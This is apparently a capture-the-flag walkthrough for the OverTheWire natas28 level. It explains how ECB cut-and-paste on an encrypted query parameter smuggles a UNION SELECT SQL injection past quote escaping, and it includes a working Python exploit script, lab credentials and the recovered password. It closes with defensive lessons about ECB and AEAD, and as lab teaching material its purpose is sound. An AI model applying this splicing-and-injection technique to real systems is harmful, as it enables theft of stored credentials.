INSTRUCTION:

http://natas28.natas.labs.overthewire.org
username: natas28   password: JWwR438wkgTsNKBbcJoowyysdM82YjeF
A "search for a joke" box. When you search, the url becomes ?query=<big base64-ish blob>. Goal: natas29 password.

SOLUTION:

first recon: search for "asdf" and look at the ?query= value, its url-encoded base64. url-decode + base64-decode it and you get raw bytes whose length is always a multiple of 16. so my search term is ENCRYPTED with a 16-byte block cipher and that ciphertext is what travels in the url. the server decrypts it and drops it into a SQL LIKE query. so if i can craft a valid ciphertext that decrypts to my own SQL, i get injection.

key observation: it's ECB mode. i confirm by sending repeated characters, identical 16-byte plaintext blocks come out as identical ciphertext blocks. ECB has no chaining, so blocks are independent and i can CUT-AND-PASTE them.

mapping it out (send "a"*0,1,2,...30 and watch where new blocks appear):
- block size = 16 bytes.
- my input starts at a fixed offset (there's a constant SQL prefix before it).
- a single quote ' gets ESCAPED (it spawns an extra block), which normally breaks my injection. the plan is to push that escaped-quote garbage into ONE block i can later DELETE from the ciphertext, leaving a clean unescaped quote boundary.

strategy: pad so a whole block is exactly the escaped-quote junk, capture the encrypted blocks, splice that one junk block out, and keep the rest, which now decrypts to a clean "' UNION SELECT password FROM users; # ...". script:

  import requests, base64
  from requests.auth import HTTPBasicAuth
  from urllib.parse import unquote, quote
  A=HTTPBasicAuth('natas28','JWwR438wkgTsNKBbcJoowyysdM82YjeF')
  def enc(s):
      r=requests.post('http://natas28.natas.labs.overthewire.org/index.php',auth=A,data={'query':s})
      return base64.b64decode(unquote(r.url.split('query=')[1]))
  # fill block3 with 10 A's, block4 with 15 A's + the quote (so the escape junk is isolated),
  # blocks 5+ carry the real injection:
  inj = "a"*10 + "a"*15 + "' UNION SELECT password FROM users; # -- "
  code = enc(inj)
  fixed = code[0:48] + code[64:]          # drop the 4th block (bytes 48..64) = the escaped-quote block
  r=requests.get('http://natas28.natas.labs.overthewire.org/search.php/?query='+quote(base64.b64encode(fixed)),auth=A)
  print(r.text)

the spliced ciphertext decrypts to my UNION and the page lists the users' passwords:
airooCaiseiyee8he8xongien9euhe8b

password for natas29:
airooCaiseiyee8he8xongien9euhe8b

KNOWLEDGE:

ECB (Electronic Code Book) encrypts each 16-byte block independently, so equal plaintext blocks -> equal ciphertext blocks, and blocks can be reordered/removed/duplicated without the key ("ECB cut-and-paste"). encrypting data and shipping it to the client does NOT make it tamper-proof if the mode has no integrity, here i rearranged ciphertext to smuggle a clean SQL injection past the server-side quote escaping. lessons: never use ECB; use an AEAD mode (AES-GCM) that authenticates the ciphertext so any splicing is rejected; and don't trust "encrypted" client data as if it were validated.
